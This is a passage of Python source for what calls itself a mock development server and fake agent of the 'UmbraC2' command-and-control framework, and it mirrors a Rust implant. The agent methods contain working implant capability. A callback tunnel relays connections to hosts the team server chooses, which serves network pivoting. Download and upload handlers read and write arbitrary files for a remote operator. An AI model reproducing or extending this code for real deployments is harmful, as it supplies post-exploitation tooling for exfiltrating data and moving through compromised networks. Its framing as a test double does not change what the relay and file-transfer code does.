    def _tunnel(self, args: Dict[str, Any]) -> Tuple[int, bytes, str, Dict[str, Any]]:
        """Open a callback session with the team server."""
        sid = str(args.get("stream", ""))
        if not sid:
            return 1, b"", "tunnel requires args.stream", {}
        t = threading.Thread(target=self._tunnel_callback, args=(sid,), daemon=True)
        t.start()
        return 0, f"tunnel session {sid} opened\n".encode(), "", {}

    def _tunnel_callback(self, sid: str) -> None:
        host, _, port = self.server.rpartition(":")
        try:
            sock = socket.create_connection((host, int(port)), timeout=5)
        except OSError:
            return
        stream = netio.Stream(sock, timeout=30)
        try:
            meta = dict(self.meta)
            meta["tunnel"] = sid
            result = handshake.client_handshake(
                stream,
                psk=self.psk,
                role=crypto.ROLE_AGENT,
                ident=self.agent_id,
                meta=meta,
            )
            sess = result.session
            gate = netio.SendGate(sess, stream)
            gate.send(wire.MsgType.TUNNEL_OPEN, {"stream": sid, "op": "ready"})
            targets: Dict[str, socket.socket] = {}
            while True:
                msg_type, body = sess.decrypt_message(stream.recv_frame())
                if msg_type == wire.MsgType.TUNNEL_OPEN and str(body.get("op", "")) == "open":
                    stream_id = str(body.get("stream", ""))
                    target_host = str(body.get("host", ""))
                    target_port = int(body.get("port", 0) or 0)
                    threading.Thread(
                        target=self._tunnel_stream,
                        args=(gate, stream_id, target_host, target_port, targets),
                        daemon=True,
                    ).start()
                elif msg_type == wire.MsgType.TUNNEL_DATA:
                    stream_id = str(body.get("stream", ""))
                    target = targets.get(stream_id)
                    if target is not None:
                        try:
                            target.sendall(bytes(body.get("data") or b""))
                        except OSError:
                            pass
                elif msg_type == wire.MsgType.TUNNEL_CLOSE:
                    stream_id = str(body.get("stream", ""))
                    target = targets.pop(stream_id, None)
                    if target is not None:
                        try:
                            # A close does not wake the thread that reads
                            # the socket: the shutdown does.
                            target.shutdown(socket.SHUT_RDWR)
                        except OSError:
                            pass
                        try:
                            target.close()
                        except OSError:
                            pass
        except Exception:
            pass
        finally:
            stream.close()

    def _tunnel_stream(
        self,
        gate: netio.SendGate,
        stream_id: str,
        host: str,
        port: int,
        targets: Dict[str, socket.socket],
    ) -> None:
        """Connect to the target the server asked for and relay it."""
        try:
            target = socket.create_connection((host, port), timeout=5)
            # The connect timeout must not turn into an idle timeout: a quiet
            # target is normal.
            target.settimeout(None)
        except OSError as exc:
            gate.send(
                wire.MsgType.TUNNEL_OPEN,
                {"stream": stream_id, "op": "result", "ok": False, "err": str(exc)},
            )
            return
        targets[stream_id] = target
        gate.send(
            wire.MsgType.TUNNEL_OPEN,
            {"stream": stream_id, "op": "result", "ok": True},
        )

        def pump() -> None:
            try:
                while True:
                    data = target.recv(32768)
                    if not data:
                        break
                    gate.send(wire.MsgType.TUNNEL_DATA, {"stream": stream_id, "data": data})
            except OSError:
                pass
            finally:
                try:
                    gate.send(
                        wire.MsgType.TUNNEL_CLOSE,
                        {"stream": stream_id, "reason": "the target closed the connection"},
                    )
                except Exception:
                    pass

        t = threading.Thread(target=pump, daemon=True)
        t.start()

    # -- chunked transfer (mirrors implant/rust/src/task.rs) --------------
    def _download(self, args: Dict[str, Any]) -> Tuple[int, bytes, str, Dict[str, Any]]:
        path = str(args.get("path", ""))
        if not path:
            return 1, b"", "download requires args.path", {}
        offset = int(args.get("offset", 0) or 0)
        limit = int(args.get("limit", CHUNK_MAX) or CHUNK_MAX)
        limit = max(1, min(limit, CHUNK_MAX))
        try:
            size = os.path.getsize(path)
            if offset > size:
                return 1, b"", f"download {path}: offset {offset} past end ({size})", {}
            with open(path, "rb") as fh:
                fh.seek(offset)
                chunk = fh.read(limit)
        except OSError as exc:
            return 1, b"", f"download {path}: {exc}", {}
        eof = offset + len(chunk) >= size
        return 0, chunk, "", {
            "total": size,
            "offset": offset,
            "eof": eof,
            "sha256": hashlib.sha256(chunk).hexdigest(),
        }

    def _upload(self, args: Dict[str, Any]) -> Tuple[int, bytes, str, Dict[str, Any]]:
        path = str(args.get("path", ""))
        data = args.get("data", b"")
        data = bytes(data) if isinstance(data, (bytes, bytearray)) else bytes(str(data), "utf-8")
        offset = int(args.get("offset", 0) or 0)
        eof = bool(args.get("eof", True))
        if not path:
            return 1, b"", "upload requires args.path", {}
        try:
            mode = "wb" if offset == 0 else "r+b"
            with open(path, mode) as fh:
                fh.seek(offset)
                fh.write(data)
        except OSError as exc:
            return 1, b"", f"upload {path}: {exc}", {}
        written = offset + len(data)
        meta: Dict[str, Any] = {"written": written, "eof": eof}
        if eof:
            try:
                with open(path, "rb") as fh:
                    whole = fh.read()
            except OSError as exc:
                return 1, b"", f"upload {path}: verify: {exc}", {}
            meta["total"] = len(whole)
            meta["sha256"] = hashlib.sha256(whole).hexdigest()
        return 0, f"wrote {len(data)} bytes at offset {offset} to {path}\n".encode(), "", meta


# ---------------------------------------------------------------------------
# CLI
# ---------------------------------------------------------------------------
def main(argv: Optional[List[str]] = None) -> int:
    parser = argparse.ArgumentParser(description="UmbraC2 development server (test double)")
    parser.add_argument("--host", default="127.0.0.1")
    parser.add_argument("--port", type=int, default=4002)
    parser.add_argument("--psk", default=os.environ.get("UMBRA_AGENT_PSK", ""), help="agent PSK (hex)")
    parser.add_argument(
        "--operator",
        action="append",
        default=[],
        metavar="NAME:TOKEN",
        help="operator credentials (repeatable)",
    )
    parser.add_argument("--spawn-agent", action="store_true", help="also start a fake agent")
    parser.add_argument("--tls-cert", default="", help="PEM certificate of the TLS listener")
    parser.add_argument("--tls-key", default="", help="PEM key of the TLS listener")
    parser.add_argument(
        "--tls-ca",
        default="",
        help="PEM bundle of the client CA (the listener then requires a client certificate)",
    )
    parser.add_argument(
        "--tls-client-spki",
        default="",
        help="pinned public key of the clients (hex SHA-256 of the "
        "SubjectPublicKeyInfo; several pins may be separated by commas)",
    )
    parser.add_argument(
        "--agent-interval",
        type=float,
        default=2.0,
        metavar="SECONDS",
        help="fake agent beacon interval (default 2.0; tests use 0.3 directly)",
    )
    args = parser.parse_args(argv)

    psk = bytes.fromhex(args.psk) if args.psk else crypto.random_bytes(32)
    operators: Dict[str, bytes] = {}
    for item in args.operator:
        name, _, token = item.partition(":")
        if not name or not token:
            parser.error("--operator must be NAME:TOKEN")
        operators[name] = token.encode()
    if not operators:
        token = crypto.random_bytes(16).hex()
        operators["operator"] = token.encode()

    server = MockServer(
        psk,
        operators,
        args.host,
        args.port,
        tls_cert=args.tls_cert,
        tls_key=args.tls_key,
        tls_client_ca=args.tls_ca,
        tls_client_spki=args.tls_client_spki,
    )
    host, port = server.start()
    print(f"[mock] agent PSK   : {psk.hex()}")
    for name, token in operators.items():
        print(f"[mock] operator    : {name}:{token.decode()}")
    print(f"[mock] listening   : {host}:{port}")
    if args.tls_cert:
        print("[mock] tls         : mutual TLS is on")

    agent: Optional[FakeAgent] = None
    if args.spawn_agent:
        # 2 s keeps the operator event stream readable; the test-suite builds
        # FakeAgent directly with a much shorter interval.
        agent = FakeAgent(f"{host}:{port}", psk, "agent-mock-1", interval=args.agent_interval,
                          vpn_addr=server.vpn.address())
        agent.start()
        print(f"[mock] fake agent  : {agent.agent_id}")

    try:
        while True:
            time.sleep(0.5)
    except KeyboardInterrupt:
        print("\n[mock] shutting down")
    finally:
        if agent:
            agent.stop()
        server.stop()
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
